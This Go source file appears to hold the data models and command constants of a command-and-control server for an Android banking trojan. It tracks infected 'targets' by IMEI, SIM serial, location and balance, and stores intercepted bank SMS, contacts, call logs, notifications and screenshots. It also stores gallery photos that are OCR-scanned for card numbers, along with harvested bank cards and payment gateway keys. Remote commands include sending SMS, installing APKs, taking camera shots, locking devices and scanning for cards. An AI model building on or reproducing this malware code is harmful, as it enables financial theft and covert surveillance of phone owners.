package main

import "time"

type Target struct {
	ID               uint      `json:"id" gorm:"primaryKey"`
	DeviceID         string    `json:"device_id" gorm:"uniqueIndex;size:255"`
	DeviceName       string    `json:"device_name"`
	Manufacturer     string    `json:"manufacturer"`
	Model            string    `json:"model"`
	AndroidVersion   string    `json:"android_version"`
	SDKVersion       int       `json:"sdk_version"`
	AppVersion       string    `json:"app_version"`
	AppName          string    `json:"app_name"`
	IPAddress        string    `json:"ip_address"`
	Status           string    `json:"status" gorm:"default:offline"`
	BatteryLevel     int       `json:"battery_level"`
	IsCharging       bool      `json:"is_charging"`
	StorageTotal     int64     `json:"storage_total"`
	StorageFree      int64     `json:"storage_free"`
	RAMTotal         int64     `json:"ram_total"`
	RAMFree          int64     `json:"ram_free"`
	CPUArch          string    `json:"cpu_arch"`
	Resolution       string    `json:"resolution"`
	DPI              int       `json:"dpi"`
	Operator         string    `json:"operator"`
	SIMSerial        string    `json:"sim_serial"`
	IMEI             string    `json:"imei"`
	Serial           string    `json:"serial"`
	Language         string    `json:"language"`
	Timezone         string    `json:"timezone"`
	IsRooted         bool      `json:"is_rooted"`
	IsEmulator       bool      `json:"is_emulator"`
	TotalBalance     int64     `json:"total_balance"`
	Uptime           int       `json:"uptime"`
	LastSeen         string    `json:"last_seen"`
	Latitude         float64   `json:"latitude"`
	Longitude        float64   `json:"longitude"`
	LocationAccuracy float64   `json:"location_accuracy"`
	CreatedAt        time.Time `json:"created_at"`
	UpdatedAt        time.Time `json:"updated_at"`
}

type Message struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	TargetID    uint      `json:"target_id" gorm:"index"`
	PhoneNumber string    `json:"phone_number"`
	Content     string    `json:"content" gorm:"type:text"`
	Direction   string    `json:"direction"`
	Timestamp   string    `json:"timestamp"`
	IsBankMsg   bool      `json:"is_bank_msg" gorm:"default:false"`
	CreatedAt   time.Time `json:"created_at" gorm:"index"`
}

type Command struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	TargetID  uint      `json:"target_id" gorm:"index"`
	Type      string    `json:"type"`
	Payload   string    `json:"payload" gorm:"type:text"`
	Status    string    `json:"status" gorm:"default:pending"`
	CreatedAt time.Time `json:"created_at"`
}

type Contact struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	TargetID    uint      `json:"target_id" gorm:"index"`
	Name        string    `json:"name"`
	PhoneNumber string    `json:"phone_number"`
	IsFavorite  bool      `json:"is_favorite"`
	CreatedAt   time.Time `json:"created_at"`
}

type AppInfo struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	TargetID    uint      `json:"target_id" gorm:"index"`
	PackageName string    `json:"package_name"`
	AppName     string    `json:"app_name"`
	VersionName string    `json:"version_name"`
	VersionCode int       `json:"version_code"`
	IsBankApp   bool      `json:"is_bank_app" gorm:"default:false"`
	IsSystem    bool      `json:"is_system" gorm:"default:false"`
	Size        int64     `json:"size"`
	CreatedAt   time.Time `json:"created_at"`
}

type Screenshot struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	TargetID  uint      `json:"target_id" gorm:"index"`
	FileName  string    `json:"file_name"`
	FilePath  string    `json:"file_path"`
	FileData  string    `json:"file_data" gorm:"type:text"`
	FileSize  int64     `json:"file_size"`
	CreatedAt time.Time `json:"created_at"`
}

type GalleryPhoto struct {
	ID             uint       `json:"id" gorm:"primaryKey"`
	TargetID       uint       `json:"target_id" gorm:"index"`
	FileName       string     `json:"file_name"`
	FilePath       string     `json:"file_path"`
	FileData       string     `json:"file_data" gorm:"type:text"`
	MimeType       string     `json:"mime_type"`
	FileSize       int64      `json:"file_size"`
	Width          int        `json:"width"`
	Height         int        `json:"height"`
	Latitude       float64    `json:"latitude"`
	Longitude      float64    `json:"longitude"`
	HasCardData    bool       `json:"has_card_data" gorm:"default:false"`
	OCRText        string     `json:"ocr_text" gorm:"type:text"`
	OCRCards       string     `json:"ocr_cards" gorm:"type:text"`
	OCRDone        bool       `json:"ocr_done" gorm:"default:false"`
	OCRProcessedAt *time.Time `json:"ocr_processed_at"`
	CreatedAt      time.Time  `json:"created_at" gorm:"index"`
}

type BankCard struct {
	ID         uint      `json:"id" gorm:"primaryKey"`
	TargetID   uint      `json:"target_id" gorm:"index"`
	CardNumber string    `json:"card_number" gorm:"index"`
	BankName   string    `json:"bank_name"`
	HolderName string    `json:"holder_name"`
	Source     string    `json:"source"`
	Confidence float64   `json:"confidence"`
	CreatedAt  time.Time `json:"created_at"`
}

type Gateway struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	Name        string    `json:"name"`
	BankName    string    `json:"bank_name"`
	MerchantID  string    `json:"merchant_id"`
	APIKey      string    `json:"api_key"`
	CallbackURL string    `json:"callback_url"`
	IsActive    bool      `json:"is_active" gorm:"default:true"`
	CreatedAt   time.Time `json:"created_at"`
}

type Transaction struct {
	ID           uint      `json:"id" gorm:"primaryKey"`
	TargetID     uint      `json:"target_id" gorm:"index"`
	GatewayID    uint      `json:"gateway_id" gorm:"index"`
	Amount       int64     `json:"amount"`
	Status       string    `json:"status" gorm:"default:pending"`
	TrackingCode string    `json:"tracking_code"`
	ReferenceID  string    `json:"reference_id"`
	CreatedAt    time.Time `json:"created_at"`
}

type APKVersion struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	VersionName string    `json:"version_name"`
	VersionCode int       `json:"version_code"`
	FileName    string    `json:"file_name"`
	FilePath    string    `json:"file_path"`
	PackageName string    `json:"package_name"`
	FileSize    int64     `json:"file_size"`
	Caption     string    `json:"caption" gorm:"type:text"`
	CreatedAt   time.Time `json:"created_at"`
}

type APKTemplate struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	Name      string    `json:"name"`
	FileName  string    `json:"file_name"`
	FilePath  string    `json:"file_path"`
	FileSize  int64     `json:"file_size"`
	Checksum  string    `json:"checksum"`
	CreatedAt time.Time `json:"created_at"`
}

type AlertLog struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	Type      string    `json:"type"`
	Title     string    `json:"title"`
	Message   string    `json:"message" gorm:"type:text"`
	TargetID  uint      `json:"target_id" gorm:"index"`
	Sent      bool      `json:"sent" gorm:"default:false"`
	CreatedAt time.Time `json:"created_at" gorm:"index"`
}

type CallRecord struct {
	ID          uint      `json:"id" gorm:"primaryKey"`
	TargetID    uint      `json:"target_id" gorm:"index"`
	PhoneNumber string    `json:"phone_number"`
	Type        string    `json:"type"`
	Duration    int       `json:"duration"`
	CreatedAt   time.Time `json:"created_at"`
}

type Notification struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	TargetID  uint      `json:"target_id" gorm:"index"`
	AppName   string    `json:"app_name"`
	Title     string    `json:"title"`
	Text      string    `json:"text" gorm:"type:text"`
	CreatedAt time.Time `json:"created_at"`
}

type LocationHistory struct {
	ID        uint      `json:"id" gorm:"primaryKey"`
	TargetID  uint      `json:"target_id" gorm:"index"`
	Latitude  float64   `json:"latitude"`
	Longitude float64   `json:"longitude"`
	Accuracy  float64   `json:"accuracy"`
	Timestamp time.Time `json:"timestamp" gorm:"index"`
	CreatedAt time.Time `json:"created_at"`
}

type Webhook struct {
	ID          uint       `json:"id" gorm:"primaryKey"`
	URL         string     `json:"url"`
	Events      string     `json:"events"`
	Secret      string     `json:"secret"`
	IsActive    bool       `json:"is_active" gorm:"default:true"`
	LastSuccess *time.Time `json:"last_success"`
	LastFailure *time.Time `json:"last_failure"`
	FailCount   int        `json:"fail_count" gorm:"default:0"`
	CreatedAt   time.Time  `json:"created_at"`
}

// ==================== Constants ====================

const (
	StatusOnline  = "online"
	StatusOffline = "offline"

	DirectionIn  = "in"
	DirectionOut = "out"

	TxPending = "pending"
	TxSuccess = "success"
	TxFailed  = "failed"

	CmdReboot    = "reboot"
	CmdSms       = "send_sms"
	CmdShot      = "take_screenshot"
	CmdInstall   = "install_apk"
	CmdBroadcast = "broadcast"
	CmdCamera    = "take_camera"
	CmdLock      = "lock_device"
	CmdFetchGal  = "fetch_gallery"
	CmdScanCards = "scan_cards"
	CmdListApps  = "list_apps"
	CmdListBank  = "list_bank_apps"
)
